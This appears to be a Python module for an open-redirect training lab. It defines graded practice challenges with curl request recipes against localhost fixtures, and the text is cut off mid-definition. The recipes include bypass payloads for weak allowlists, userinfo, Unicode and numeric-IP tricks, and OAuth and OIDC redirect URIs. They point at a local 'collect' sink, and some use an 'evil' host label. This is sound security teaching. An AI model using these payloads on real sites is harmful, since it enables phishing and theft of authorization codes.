"""Public learning-path content, intentionally separate from ground truth.

This module contains only learner-facing instructions. It does not import the
manifest or expose expected labels, case IDs, or evaluator metadata.

INTEGRATION NOTE (changes on the claude/exp-learning branch)
------------------------------------------------------------
The practice path was expanded from 20 to 35 exercises spanning Levels 0-6
(Easy -> Hard) and covering more of the lab's input-surface families: the
query-parameter zoo, redirect status variants, Refresh/meta-refresh, path
segments, Host/Referer/Forwarded/X-Original-URL headers, login/logout return
values, array parameters, weak-allowlist bypasses, decode/normalization tricks,
multi-hop redirect chains, the browser DOM navigation sinks, and an OIDC
post-logout flow kept conceptually separate from the SAML RelayState exercise.

Non-leak design:
  * This module never imports ``redirect_academy.manifest`` and embeds no
    private ``case_id`` values nor any per-route ``expected`` (vulnerable/safe)
    answer key.
  * The only occurrences of the word "vulnerable" are inside the literal
    request recipe ``mode=vulnerable``, which is a request mode the learner
    chooses when probing the identity-service fixture -- it is NOT a statement
    about whether a route is vulnerable. The non-leak test asserts
    count("vulnerable") == count("mode=vulnerable").
  * Self-grading is browser-local and self-reported: the learner records which
    outcome *they* observed from a fixed option set shared by every exercise.
    No correct answer is stored, served, or compared, so the ground truth is
    never revealed. See redirect_academy/static/ACADEMY_NOTES.md.
"""

from __future__ import annotations

from dataclasses import dataclass
from html import escape
from urllib.parse import quote, urlencode


@dataclass(frozen=True, slots=True)
class Challenge:
    challenge_id: str
    level: int
    difficulty: str
    title: str
    objective: str
    runtime: str
    surface: str
    method: str
    route: str
    request_example: str
    open_url: str | None
    hints: tuple[str, str, str]
    evidence: tuple[str, ...]
    control_url: str | None
    control_request_example: str | None = None


PORTAL = "http://localhost:8181"
IDP = "http://localhost:8182"
NODE = "http://localhost:8185"
JAVA = "http://localhost:8186"
ASPNET = "http://localhost:8187"
SPRING = "http://localhost:8188"
SINK = "http://localhost:8183/collect?case=academy-practice"
ENCODED_SINK = quote(SINK, safe="")


def _enc(value: str) -> str:
    return quote(value, safe="")


def _sink(marker: str) -> str:
    """Build a controlled attacker-sink URL for a practice marker (not a case_id)."""
    return f"http://localhost:8183/collect?case=academy-{marker}"


# A leading "/\\" path that a browser normalizes into a protocol-relative "//"
# network-path reference. Kept as a plain constant so no backslash appears inside
# an f-string replacement field (unsupported on the py311 target).
_BACKSLASH_PROBE = "/\\localhost:8183/collect?case=academy-backslash"


def _get_url(origin: str, path: str, parameter: str, value: str = SINK) -> str:
    return f"{origin}{path}?{urlencode({parameter: value})}"


CHALLENGES: tuple[Challenge, ...] = (
    Challenge(
        "trace-location", 0, "Easy", "Trace a direct redirect",
        "Determine whether a query value influences the response destination and identify the evidence that proves it.",
        "Python / HTTP", "Query parameter", "GET", "/redirect/raw?url={destination}",
        f"curl -i '{PORTAL}/redirect/raw?url={ENCODED_SINK}'",
        _get_url(PORTAL, "/redirect/raw", "url"),
        ("Start with the response status and headers.", "Compare the supplied value with the Location header.", "Follow the response and record the final origin and sink event."),
        ("HTTP status", "Location header", "Final URL or sink event"),
        _get_url(PORTAL, "/navigation/approved", "url", f"{PORTAL}/dashboard"),
    ),
    Challenge(
        "parameter-alias", 0, "Easy", "Compare redirect parameter names",
        "Check whether a less common return parameter behaves differently from the obvious destination parameter.",
        "Python / HTTP", "Query parameter", "GET", "/redirect/return-to?returnTo={destination}",
        f"curl -i '{_get_url(PORTAL, '/redirect/return-to', 'returnTo')}'",
        _get_url(PORTAL, "/redirect/return-to", "returnTo"),
        ("Look at the form and route naming conventions.", "Try a controlled destination in the return parameter.", "Repeat with another alias and compare response headers."),
        ("Request URL", "Status code", "Location header"),
        f"{PORTAL}/redirect/alias-safe?returnTo={ENCODED_SINK}",
    ),
    Challenge(
        "post-form", 1, "Medium", "Follow a POST form return value",
        "Trace a destination from an HTML form field into a redirect response.",
        "Python / HTTP", "POST form", "POST", "/redirect/post (field: next)",
        f"curl -i -X POST '{PORTAL}/redirect/post' --data-urlencode 'next={SINK}'",
        None,
        ("Identify the field that is submitted after the action.", "Use a controlled sink URL as the field value.", "Inspect the response without automatically following redirects."),
        ("Submitted form field", "303 or Location response", "Final destination"),
        None,
        f"curl -i -X POST '{PORTAL}/redirect/post-safe' --data-urlencode 'next=/dashboard'\\ncurl -i -X POST '{PORTAL}/redirect/post-safe' --data-urlencode 'next={SINK}'",
    ),
    Challenge(
        "json-body", 1, "Medium", "Trace a JSON destination field",
        "Determine whether a JSON request body can influence the Location response.",
        "Python / HTTP", "JSON body", "POST", "/redirect/json (field: destination)",
        f"curl -i -X POST '{PORTAL}/redirect/json' -H 'Content-Type: application/json' -d '{{\"destination\":\"{SINK}\"}}'",
        None,
        ("Check the accepted HTTP method and content type.", "Send a JSON object with the destination field.", "Compare the response Location value to the JSON input."),
        ("JSON request body", "Response status", "Location header"),
        None,
        f"curl -i -X POST '{PORTAL}/redirect/json-safe' -H 'Content-Type: application/json' -d '{{\"destination\":\"/dashboard\"}}'\\ncurl -i -X POST '{PORTAL}/redirect/json-safe' -H 'Content-Type: application/json' -d '{{\"destination\":\"{SINK}\"}}'",
    ),
    Challenge(
        "forwarded-host", 1, "Medium", "Inspect forwarding-header influence",
        "Assess whether a proxy-related request header is trusted when constructing a redirect destination.",
        "Python / HTTP", "X-Forwarded-Host header", "GET", "/redirect/header",
        f"curl -i '{PORTAL}/redirect/header' -H 'X-Forwarded-Host: localhost:8183'",
        None,
        ("Inspect which request headers the route reads.", "Set the header to the controlled sink authority.", "Check whether the response uses the supplied authority."),
        ("Request headers", "Location header", "Sink event"),
        None,
        f"curl -i '{PORTAL}/redirect/forwarded-safe' -H 'X-Forwarded-Host: localhost:8183'",
    ),
    Challenge(
        "hpp", 2, "Medium", "Compare repeated query parameters",
        "Check whether duplicate values are interpreted consistently by validation and redirect logic.",
        "Python / HTTP", "Duplicate query parameters", "GET", "/redirect/hpp?next={first}&next={second}",
        f"curl -i '{PORTAL}/redirect/hpp?next={quote(PORTAL + '/dashboard', safe='')}&next={ENCODED_SINK}'",
        f"{PORTAL}/redirect/hpp?next={quote(PORTAL + '/dashboard', safe='')}&next={ENCODED_SINK}",
        ("Send the same parameter name twice.", "Use a local dashboard value first and the controlled sink second.", "Compare the value checked with the value emitted in Location."),
        ("Raw query string", "Parameter order", "Location header"),
        f"{PORTAL}/redirect/hpp-safe?next={quote('/dashboard', safe='')}&next={ENCODED_SINK}",
    ),
    Challenge(
        "origin-prefix-check", 2, "Medium", "Challenge an origin-prefix check",
        "Determine whether a string-prefix decision matches the browser's parsed destination authority.",
        "Python / HTTP", "URL validation", "GET", "/account/continue?url={destination}",
        f"curl -i '{PORTAL}/account/continue?url={quote(PORTAL + '@localhost:8183/collect?case=academy-prefix', safe='')}'",
        f"{PORTAL}/account/continue?url={quote(PORTAL + '@localhost:8183/collect?case=academy-prefix', safe='')}",
        ("Do not judge the URL by its visible prefix alone.", "Separate userinfo from the authority and hostname.", "Parse the URL and compare its actual host and port with the trusted origin."),
        ("Raw destination string", "Parsed scheme / host / port", "Location and final origin"),
        f"{PORTAL}/validation/strict?url={quote(SINK, safe='')}",
    ),
    Challenge(
        "python-urljoin", 3, "High", "Test network-path resolution in Python",
        "Observe how a network-path reference interacts with a base URL passed to the Python standard-library resolver.",
        "Python 3 / urllib.parse", "Relative URL resolution", "GET", "/framework/python/urljoin?next={reference}",
        f"curl -i '{_get_url(PORTAL, '/framework/python/urljoin', 'next', '//localhost:8183/collect?case=academy-python')}'",
        _get_url(PORTAL, "/framework/python/urljoin", "next", "//localhost:8183/collect?case=academy-python"),
        ("Identify the base URL passed to the resolver.", "Distinguish a root-relative path from a network-path reference.", "Check the resolved authority, not just whether the input begins with a slash."),
        ("Original reference", "Resolved URL", "Location header"),
        _get_url(PORTAL, "/framework/python/relative-safe", "next", "//localhost:8183/collect?case=academy-python"),
    ),
    Challenge(
        "client-query-source", 3, "High", "Follow a browser query source",
        "Trace a query-string source into a JavaScript navigation sink in a real browser.",
        "Browser / JavaScript", "Query-to-DOM", "GET", "/client/query?url={destination}",
        f"{PORTAL}/client/query?url={ENCODED_SINK}",
        _get_url(PORTAL, "/client/query", "url"),
        ("An HTTP response alone may not prove the browser navigation.", "Inspect the page script for its source and sink.", "Use a real browser and check the final origin and controlled sink event."),
        ("DOM source", "JavaScript sink", "Browser final URL", "Sink event"),
        _get_url(PORTAL, "/client/query-safe", "url", SINK),
    ),
    Challenge(
        "oauth-return", 4, "Hard", "Inspect an OAuth redirect URI decision",
        "Examine how a synthetic identity service validates a registered client return URI.",
        "Python / OAuth fixture", "OAuth redirect_uri", "GET", "/authorize?client_id=academy-client&redirect_uri={uri}",
        f"curl -i '{IDP}/authorize?client_id=academy-client&mode=vulnerable&redirect_uri={quote(PORTAL + '@localhost:8183/collect?case=academy-oauth', safe='')}&state=training'",
        f"{IDP}/authorize?client_id=academy-client&mode=vulnerable&redirect_uri={quote(PORTAL + '@localhost:8183/collect?case=academy-oauth', safe='')}&state=training",
        ("Check which client is registered and which redirect URI it expects.", "Compare the registered URI with the supplied one structurally.", "Treat the returned code as a synthetic marker, not a credential."),
        ("Client registration", "Redirect URI comparison", "Returned state and final origin"),
        f"{IDP}/authorize?client_id=academy-client&mode=secure&redirect_uri={quote(PORTAL + '@localhost:8183/collect?case=academy-oauth', safe='')}&state=training",
    ),
    Challenge(
        "relaystate-return", 4, "Hard", "Review a SAML-style RelayState return",
        "Determine whether a post-assertion destination is restricted to registered local application routes.",
        "Python / SAML-style fixture", "RelayState", "GET", "/saml/acs?RelayState={destination}",
        f"curl -i '{PORTAL}/saml/acs?{urlencode({'RelayState': SINK})}'",
        f"{PORTAL}/saml/acs?{urlencode({'RelayState': SINK})}",
        ("Treat RelayState as untrusted input unless the flow binds it to an expected request.", "Try a destination at the controlled local sink.", "This fixture models redirect handling only, not signed SAML message validation."),
        ("RelayState input", "Location header", "Fixture scope limitations"),
        f"{PORTAL}/saml/acs-safe?{urlencode({'RelayState': SINK})}",
    ),
    Challenge(
        "node-parser", 4, "Hard", "Compare Node.js URL parser behaviour",
        "Compare legacy url.parse() output with the WHATWG URL API and observe the emitted redirect value.",
        "Node.js 22", "URL parser differential", "GET", "/framework/node/legacy-triple-slash?next={value}",
        f"curl -i '{_get_url(NODE, '/framework/node/legacy-triple-slash', 'next', 'http:///localhost:8183/collect?case=academy-node')}'",
        _get_url(NODE, "/framework/node/legacy-triple-slash", "next", "http:///localhost:8183/collect?case=academy-node"),
        ("Compare legacy and WHATWG parsing of the same value.", "Check whether the legacy parser exposes an empty hostname.", "Confirm browser normalization separately; the parser comparison endpoint is diagnostic only."),
        ("Legacy parser fields", "WHATWG origin", "Location header"),
        _get_url(NODE, "/framework/node/whatwg-triple-safe", "next", "http:///localhost:8183/collect?case=academy-node"),
    ),
    Challenge(
        "java-host-port", 5, "Hard", "Check Java URI host and port separately",
        "Determine whether a host-only allowlist accidentally accepts another service on the same hostname.",
        "Java 21 / java.net.URI", "URI authority", "GET", "/framework/java/uri-host-only?next={uri}",
        f"curl -i '{_get_url(JAVA, '/framework/java/uri-host-only', 'next')}'",
        _get_url(JAVA, "/framework/java/uri-host-only", "next"),
        ("Inspect getHost() and getPort() independently.", "All Academy services use localhost but different ports.", "Compare the host-only route with the exact-origin control."),
        ("URI scheme", "URI host", "URI port", "Location header"),
        _get_url(JAVA, "/framework/java/exact-origin-safe", "next"),
    ),
    Challenge(
        "java-uri-resolve", 5, "Hard", "Test Java network-path URI resolution",
        "Observe how URI.resolve() handles a non-absolute reference that carries its own authority.",
        "Java 21 / java.net.URI", "URI resolution", "GET", "/framework/java/uri-resolve?next={reference}",
        f"curl -i '{_get_url(JAVA, '/framework/java/uri-resolve', 'next', '//localhost:8183/collect?case=academy-java')}'",
        _get_url(JAVA, "/framework/java/uri-resolve", "next", "//localhost:8183/collect?case=academy-java"),
        ("Check isAbsolute() and getRawAuthority().", "A relative reference can still replace the base authority.", "Compare the resolved URI with the strict-relative implementation."),
        ("Original URI", "Resolved URI", "Location header"),
        _get_url(JAVA, "/framework/java/relative-safe", "next", "//localhost:8183/collect?case=academy-java"),
    ),
    Challenge(
        "aspnet-host-port", 6, "Hard", "Inspect ASP.NET Core host-only validation",
        "Check whether a URI allowlist compares the port as well as the hostname before issuing a redirect.",
        ".NET 10 / ASP.NET Core", "Framework URL validation", "GET", "/framework/aspnet/host-only?next={destination}",
        f"curl -i '{_get_url(ASPNET, '/framework/aspnet/host-only', 'next')}'",
        _get_url(ASPNET, "/framework/aspnet/host-only", "next"),
        ("Parse the destination as an absolute URI.", "Compare the hostname with the configured service origin, then inspect whether the port participates in the decision.", "Retest with the exact-origin control and record both Location outcomes."),
        ("Input URI", "Parsed hostname and port", "Status and Location headers"),
        _get_url(ASPNET, "/framework/aspnet/exact-origin-safe", "next"),
    ),
    Challenge(
        "aspnet-network-path", 6, "Hard", "Test ASP.NET Core network-path handling",
        "Determine whether a leading-slash test distinguishes a local path from a network-path reference.",
        ".NET 10 / ASP.NET Core", "Framework URL validation", "GET", "/framework/aspnet/relative-prefix?next={reference}",
        f"curl -i '{_get_url(ASPNET, '/framework/aspnet/relative-prefix', 'next', '//localhost:8183/collect?case=academy-aspnet')}'",
        _get_url(ASPNET, "/framework/aspnet/relative-prefix", "next", "//localhost:8183/collect?case=academy-aspnet"),
        ("Inspect the relative-path predicate.", "A network-path reference begins with two slashes and supplies a new authority.", "Compare with the strict single-rooted path control."),
        ("Supplied reference", "Response Location", "Control rejection"),
        _get_url(ASPNET, "/framework/aspnet/relative-safe", "next", "//localhost:8183/collect?case=academy-aspnet"),
    ),
    Challenge(
        "spring-userinfo-prefix", 6, "Hard", "Review Spring Boot prefix allowlisting",
        "Trace how URI user-info can make a raw trusted-prefix check disagree with the parsed destination authority.",
        "Spring Boot 4.2.1 / Spring MVC", "Framework URL validation", "GET", "/framework/spring/prefix-authority?next={destination}",
        f"curl -i '{_get_url(SPRING, '/framework/spring/prefix-authority', 'next', 'http://localhost:8188@localhost:8183/collect?case=academy-spring')}'",
        _get_url(SPRING, "/framework/spring/prefix-authority", "next", "http://localhost:8188@localhost:8183/collect?case=academy-spring"),
        ("Compare the raw prefix check with URI parsing.", "Inspect getRawUserInfo(), getHost() and getPort() independently.", "Retest the exact-origin control, which rejects user-info and the sink port."),
        ("Raw input string", "Parsed user-info / host / port", "Location header"),
        _get_url(SPRING, "/framework/spring/exact-origin-safe", "next", "http://localhost:8188@localhost:8183/collect?case=academy-spring"),
    ),
    Challenge(
        "spring-network-path", 6, "Hard", "Test Spring MVC relative-path validation",
        "Determine whether treating every leading slash as local allows a network-path reference to replace the authority.",
        "Spring Boot 4.2.1 / Spring MVC", "Framework URL validation", "GET", "/framework/spring/relative-prefix?next={reference}",
        f"curl -i '{_get_url(SPRING, '/framework/spring/relative-prefix', 'next', '//localhost:8183/collect?case=academy-spring')}'",
        _get_url(SPRING, "/framework/spring/relative-prefix", "next", "//localhost:8183/collect?case=academy-spring"),
        ("Inspect how the route recognizes local paths.", "Resolve the supplied URI against the configured Spring origin.", "Compare with the single-rooted relative-path control."),
        ("Supplied URI", "Resolved authority", "Primary and control responses"),
        _get_url(SPRING, "/framework/spring/relative-safe", "next", "//localhost:8183/collect?case=academy-spring"),
    ),
    Challenge(
        "http-methods", 2, "Medium", "Compare redirect behavior across HTTP methods",
        "Check how redirect responses behave when the initiating request is HEAD, PUT, PATCH or DELETE, and verify that safe controls validate the destination.",
        "Python / HTTP", "HTTP method and JSON/query input", "HEAD, PUT, PATCH, DELETE",
        "/redirect/head · /redirect/put · /redirect/patch · /redirect/delete",
        (
            f"curl -i -X HEAD '{_get_url(PORTAL, '/redirect/head', 'next')}'\n"
            f"curl -i -X PUT '{PORTAL}/redirect/put' -H 'Content-Type: application/json' -d '{{\"next\":\"{SINK}\"}}'\n"
            f"curl -i -X PATCH '{PORTAL}/redirect/patch' -H 'Content-Type: application/json' -d '{{\"next\":\"{SINK}\"}}'\n"
            f"curl -i -X DELETE '{_get_url(PORTAL, '/redirect/delete', 'next')}'"
        ),
        None,
        (
            "Do not follow redirects while recording the first response; capture the original status and Location header.",
            "Compare 307 and 308 with 303: 307/308 preserve the method, while 303 changes the follow-up request to GET.",
            "A HEAD response carries redirect metadata but no response body. Retest each method against its safe counterpart."
        ),
        ("Original request method", "Status and Location", "Response body on HEAD", "Safe counterpart response"),
        None,
        (
            f"curl -i -X HEAD '{_get_url(PORTAL, '/redirect/head-safe', 'next', '/dashboard')}'\n"
            f"curl -i -X PUT '{PORTAL}/redirect/put-safe' -H 'Content-Type: application/json' -d '{{\"next\":\"/dashboard\"}}'\n"
            f"curl -i -X PATCH '{PORTAL}/redirect/patch-safe' -H 'Content-Type: application/json' -d '{{\"next\":\"/dashboard\"}}'\n"
            f"curl -i -X DELETE '{_get_url(PORTAL, '/redirect/delete-safe', 'next', '/dashboard')}'"
        ),
    ),
    Challenge(
        "fixed-external", 2, "Medium", "Distinguish a fixed destination from an open redirect",
        "Decide whether an external destination is controlled by the request or remains fixed regardless of input.",
        "Python / HTTP", "Fixed destination control", "GET", "/partners/logout?next={destination}",
        f"curl -i '{_get_url(PORTAL, '/partners/logout', 'next')}'",
        _get_url(PORTAL, "/partners/logout", "next"),
        ("Send two different destination values.", "Compare the Location response for both requests.", "A fixed external destination is not automatically an input-controlled redirect."),
        ("Two request values", "Two Location headers", "Whether the destination changes"),
        f"{PORTAL}/partners/logout",
    ),
    # --- Level 0: query-parameter reconnaissance -------------------------------
    Challenge(
        "survey-parameter-names", 0, "Easy", "Survey redirect parameter names",
        "Enumerate the common destination parameter names and confirm which ones reach the response Location.",
        "Python / HTTP", "Query parameter", "GET",
        "/redirect/{next|destination|callback|goto|target|out}?{name}={destination}",
        (
            f"curl -i '{_get_url(PORTAL, '/redirect/next', 'next', _sink('next'))}'\n"
            f"curl -i '{_get_url(PORTAL, '/redirect/destination', 'destination', _sink('destination'))}'\n"
            f"curl -i '{_get_url(PORTAL, '/redirect/callback', 'callback', _sink('callback'))}'\n"
            f"curl -i '{_get_url(PORTAL, '/redirect/goto', 'goto', _sink('goto'))}'\n"
            f"curl -i '{_get_url(PORTAL, '/redirect/target', 'target', _sink('target'))}'\n"
            f"curl -i '{_get_url(PORTAL, '/redirect/out', 'out', _sink('out'))}'"
        ),
        _get_url(PORTAL, "/redirect/next", "next"),
        ("List the destination parameter names an application might accept.",
         "Send the same controlled sink value through each parameter in turn.",
         "Record which parameter names are reflected into the Location header."),
        ("Parameter name tested", "Status code", "Location header", "Sink event"),
        f"{PORTAL}/redirect/alias-safe?returnTo={ENCODED_SINK}",
    ),
    Challenge(
        "status-code-preservation", 0, "Easy", "Compare redirect status codes",
        "Confirm that the destination is input-controlled across 301, 302, 303, 307 and 308 responses.",
        "Python / HTTP", "Query parameter", "GET", "/redirect/status/{301|302|303|307|308}?url={destination}",
        (
            f"curl -i '{_get_url(PORTAL, '/redirect/status/301', 'url', _sink('status-301'))}'\n"
            f"curl -i '{_get_url(PORTAL, '/redirect/status/302', 'url', _sink('status-302'))}'\n"
            f"curl -i '{_get_url(PORTAL, '/redirect/status/307', 'url', _sink('status-307'))}'\n"
            f"curl -i '{_get_url(PORTAL, '/redirect/status/308', 'url', _sink('status-308'))}'"
        ),
        _get_url(PORTAL, "/redirect/status/302", "url"),
        ("Note the response status for each variant without following the redirect.",
         "Check whether the same destination value is echoed regardless of status.",
         "Retest against the fixed-status control and compare the Location header."),
        ("Response status", "Location header", "Whether the destination tracks the input"),
        _get_url(PORTAL, "/redirect/status-safe/302", "url"),
    ),
    # --- Level 1: alternative response and header surfaces ---------------------
    Challenge(
        "refresh-header", 1, "Medium", "Trace a Refresh response header",
        "Determine whether a query value reaches the HTTP Refresh header used for delayed navigation.",
        "Python / HTTP", "Refresh response header", "GET", "/redirect/refresh?url={destination}",
        f"curl -i '{_get_url(PORTAL, '/redirect/refresh', 'url', _sink('refresh'))}'",
        _get_url(PORTAL, "/redirect/refresh", "url", _sink("refresh")),
        ("A Refresh header navigates the browser after a delay rather than with a 3xx status.",
         "Read the Refresh header value and compare it with the supplied destination.",
         "Retest the control, which only accepts a strict same-origin destination."),
        ("Response status", "Refresh header value", "Final destination or sink event"),
        _get_url(PORTAL, "/redirect/refresh-safe", "url", _sink("refresh")),
    ),
    Challenge(
        "meta-refresh", 1, "Medium", "Follow an HTML meta refresh",
        "Confirm whether an HTML meta refresh tag carries an input-controlled destination into the browser.",
        "Browser / HTML", "HTML meta refresh", "GET", "/redirect/meta?url={destination}",
        f"curl -i '{_get_url(PORTAL, '/redirect/meta', 'url', _sink('meta'))}'",
        _get_url(PORTAL, "/redirect/meta", "url", _sink("meta")),
        ("The HTTP status is 200; the navigation lives in a <meta http-equiv=\"refresh\"> tag.",
         "Inspect the response body and locate the content attribute URL.",
         "Open the page in a real browser and record the final origin and sink event."),
        ("Response body meta tag", "Browser final URL", "Sink event", "Control response"),
        _get_url(PORTAL, "/redirect/meta-safe", "url", _sink("meta")),
    ),
    Challenge(
        "path-segment", 1, "Medium", "Trace a path-segment destination",
        "Determine whether a URL embedded in the request path is used to build the redirect destination.",
        "Python / HTTP", "Path segment", "GET", "/redirect/path/{destination}",
        f"curl -i '{PORTAL}/redirect/path/{SINK}'",
        f"{PORTAL}/redirect/path/{SINK}",
        ("The destination is part of the path itself, not a query parameter.",
         "Place a full controlled URL after the route prefix.",
         "Compare with the single-rooted path control that keeps navigation local."),
        ("Request path", "Status code", "Location header"),
        f"{PORTAL}/redirect/path-safe/dashboard",
    ),
    Challenge(
        "host-header", 1, "Medium", "Inspect Host-header reflection",
        "Assess whether the request Host header is reflected into an absolute redirect authority.",
        "Python / HTTP", "Host header", "GET", "/redirect/host",
        f"curl -i '{PORTAL}/redirect/host' -H 'Host: localhost:8183'",
        None,
        ("Identify which request header the route reads to build the absolute URL.",
         "Override the Host header with the controlled sink authority.",
         "Retest the control, which ignores the supplied Host header."),
        ("Request Host header", "Location header", "Sink event"),
        None,
        f"curl -i '{PORTAL}/redirect/host-safe' -H 'Host: localhost:8183'",
    ),
    Challenge(
        "referer-trust", 1, "Medium", "Test Referer-header trust",
        "Determine whether the Referer header is trusted as a redirect destination.",
        "Python / HTTP", "Referer header", "GET", "/redirect/referer",
        f"curl -i '{PORTAL}/redirect/referer' -H 'Referer: {SINK}'",
        None,
        ("The Referer header is attacker-influenced in many navigation flows.",
         "Set the Referer header to the controlled sink URL.",
         "Compare with the control that validates the Referer before using it."),
        ("Request Referer header", "Location header", "Sink event"),
        None,
        f"curl -i '{PORTAL}/redirect/referer-safe' -H 'Referer: {SINK}'",
    ),
    Challenge(
        "proxy-rewrite-headers", 1, "Medium", "Compare proxy-rewrite headers",
        "Check whether proxy-oriented rewrite headers influence the redirect authority or destination.",
        "Python / HTTP", "Forwarded and X-Original-URL headers", "GET",
        "/redirect/forwarded · /redirect/original-url",
        (
            f"curl -i '{PORTAL}/redirect/forwarded' -H 'Forwarded: host=localhost:8183'\n"
            f"curl -i '{PORTAL}/redirect/original-url' -H 'X-Original-URL: {SINK}'"
        ),
        None,
        ("These headers are normally set by trusted front-end proxies, not clients.",
         "Supply each header with the controlled sink authority or URL.",
         "Retest both safe counterparts and compare the Location headers."),
        ("Request header set", "Location header", "Sink event", "Control responses"),
        None,
        (
            f"curl -i '{PORTAL}/redirect/forwarded-safe' -H 'Forwarded: host=localhost:8183'\n"
            f"curl -i '{PORTAL}/redirect/original-url-safe' -H 'X-Original-URL: {SINK}'"
        ),
    ),
    Challenge(
        "auth-return-url", 1, "Medium", "Follow login and logout return values",
        "Trace a return destination from login completion and logout continuation into a redirect.",
        "Python / HTTP", "Login/logout return value", "POST, GET",
        "/auth/login (field: return_to) · /auth/logout?continue={destination}",
        (
            f"curl -i -X POST '{PORTAL}/auth/login' --data-urlencode 'return_to={SINK}'\n"
            f"curl -i '{_get_url(PORTAL, '/auth/logout', 'continue', _sink('logout'))}'"
        ),
        _get_url(PORTAL, "/auth/logout", "continue", _sink("logout")),
        ("Authentication flows frequently carry a post-login return destination.",
         "Submit a controlled return_to field and a controlled logout continue value.",
         "Retest both safe counterparts that restrict the return destination."),
        ("Submitted return value", "Status and Location", "Sink event", "Control responses"),
        None,
        (
            f"curl -i -X POST '{PORTAL}/auth/login-safe' --data-urlencode 'return_to={SINK}'\n"
            f"curl -i '{_get_url(PORTAL, '/auth/logout-safe', 'continue', _sink('logout'))}'"
        ),
    ),
    # --- Level 2: parsing ambiguity and weak validation ------------------------
    Challenge(
        "array-parameter", 2, "Medium", "Probe bracketed array parameters",
        "Determine how a framework collapses a bracketed array parameter when choosing the redirect destination.",
        "Python / HTTP", "Array query parameter", "GET", "/redirect/array?next[]={first}&next[]={second}",
        f"curl -i '{PORTAL}/redirect/array?next[]={_enc('/dashboard')}&next[]={_enc(SINK)}'",
        f"{PORTAL}/redirect/array?next[]={_enc('/dashboard')}&next[]={_enc(SINK)}",
        ("Supply the array parameter twice with a local value and a controlled value.",
         "Observe which element the route selects when it builds the Location.",
         "Compare the validated array control that rejects external authorities."),
        ("Raw query string", "Array element selected", "Location header"),
        f"{PORTAL}/redirect/array-safe?next[]={_enc('/dashboard')}&next[]={_enc(SINK)}",
    ),
    Challenge(
        "weak-allowlist-bypass", 2, "Medium", "Defeat weak allowlist checks",
        "Craft destinations that satisfy substring, suffix and regular-expression allowlists while resolving to a foreign authority.",
        "Python / HTTP", "URL validation", "GET",
        "/navigation/external · /partners/launch · /identity/return · /session/continue",
        (
            f"curl -i '{_get_url(PORTAL, '/navigation/external', 'url', 'http://localhost:8183/collect?case=academy-substring&note=localhost:8181')}'\n"
            f"curl -i '{_get_url(PORTAL, '/partners/launch', 'url', 'http://localhost:8181.localhost:8183/collect?case=academy-suffix')}'\n"
            f"curl -i '{_get_url(PORTAL, '/identity/return', 'url', 'http://localhost:8181.localhost:8183/collect?case=academy-netloc')}'\n"
            f"curl -i '{_get_url(PORTAL, '/session/continue', 'url', 'http://localhost-8183.localhost:8183/collect?case=academy-regex')}'"
        ),
        _get_url(PORTAL, "/navigation/external", "url"),
        ("A trusted token appearing anywhere in the string is not the same as the parsed authority.",
         "Place the trusted value where the check looks, but where the browser ignores it (userinfo, a subdomain label, a query note).",
         "Parse each candidate and compare its real host and port with the strict-validation control."),
        ("Candidate destination string", "Parsed host and port", "Location header", "Strict control rejection"),
        f"{PORTAL}/validation/strict?url={ENCODED_SINK}",
    ),
    # --- Level 3: decoding, normalization, chains and the browser --------------
    Challenge(
        "decode-and-normalization", 3, "High", "Exploit decode and normalization gaps",
        "Find destinations that a validator accepts but the browser normalizes into a foreign origin.",
        "Python / Browser", "URL validation and browser normalization", "GET",
        "/account/finish · /settings/continue · /partners/open · /assets/preview · /continue/path",
        (
            f"curl -i '{_get_url(PORTAL, '/account/finish', 'url', _enc(_sink('decode')))}'\n"
            f"curl -i '{PORTAL}/partners/open?url={_enc('http://evil。localhost:8183/collect?case=academy-unicode')}'\n"
            f"curl -i '{PORTAL}/assets/preview?url={_enc('http://2130706433:8183/collect?case=academy-numeric')}'\n"
            f"curl -i '{PORTAL}/continue/path?next={_enc(_BACKSLASH_PROBE)}'"
        ),
        f"{PORTAL}/assets/preview?url={_enc('http://2130706433:8183/collect?case=academy-numeric')}",
        ("A validator may decode once, strip control characters, or only scan ASCII.",
         "Try a double-encoded URL, a Unicode dot host, a numeric IPv4 host and a backslash path.",
         "Use a real browser for the normalization cases; the HTTP response alone may not prove the final origin."),
        ("Validator input", "Browser-normalized origin", "Location or browser final URL", "Sink event"),
        f"{PORTAL}/validation/strict?url={ENCODED_SINK}",
    ),
    Challenge(
        "redirect-chain", 3, "High", "Trace a multi-hop redirect chain",
        "Follow an internal redirect chain and determine whether the final hop becomes an open redirect.",
        "Python / HTTP", "Multi-hop redirect", "GET", "/chain/start?next={destination}",
        (
            f"curl -i '{_get_url(PORTAL, '/chain/start', 'next', _sink('chain'))}'\n"
            f"curl -iL '{_get_url(PORTAL, '/chain/start', 'next', _sink('chain'))}'"
        ),
        _get_url(PORTAL, "/chain/start", "next", _sink("chain")),
        ("Record the first hop before following redirects, then follow the full chain with -L.",
         "Track how the destination value is carried across each internal hop.",
         "Compare the chain against its safe counterpart that keeps every hop local."),
        ("First-hop Location", "Intermediate hops", "Final destination or sink event", "Control response"),
        _get_url(PORTAL, "/chain/start-safe", "next", _sink("chain")),
    ),
    Challenge(
        "dom-navigation-sinks", 3, "High", "Compare browser navigation sinks",
        "Observe how different client-side navigation APIs consume an input-controlled destination.",
        "Browser / JavaScript", "Query-to-DOM navigation sinks", "GET",
        "/redirect/js · /redirect/js-assign · /redirect/js-replace · /redirect/window-open · /client/hash",
        (
            f"# Open each in a real browser and watch the final origin / sink event\n"
            f"{_get_url(PORTAL, '/redirect/js', 'url', _sink('js-href'))}\n"
            f"{_get_url(PORTAL, '/redirect/js-assign', 'url', _sink('js-assign'))}\n"
            f"{_get_url(PORTAL, '/redirect/js-replace', 'url', _sink('js-replace'))}\n"
            f"{PORTAL}/client/hash#{_sink('fragment')}"
        ),
        _get_url(PORTAL, "/redirect/js", "url", _sink("js-href")),
        ("Each script reads the destination and calls a different navigation API.",
         "Compare location.href, location.assign(), location.replace() and window.open().",
         "An HTTP response does not prove DOM navigation; confirm the final origin in a browser."),
        ("DOM source", "Navigation API used", "Browser final URL", "Sink event"),
        _get_url(PORTAL, "/redirect/js-safe", "url", _sink("js-href")),
    ),
    # --- Level 4: identity-service protocol flow (OIDC, kept separate from SAML)
    Challenge(
        "oidc-post-logout", 4, "Hard", "Inspect an OIDC post-logout redirect",
        "Examine whether RP-initiated logout validates the post-logout redirect URI exactly or only by prefix.",
        "Python / OIDC fixture", "OIDC post_logout_redirect_uri", "GET",
        "/logout?client_id=academy-client&post_logout_redirect_uri={uri}",
        (
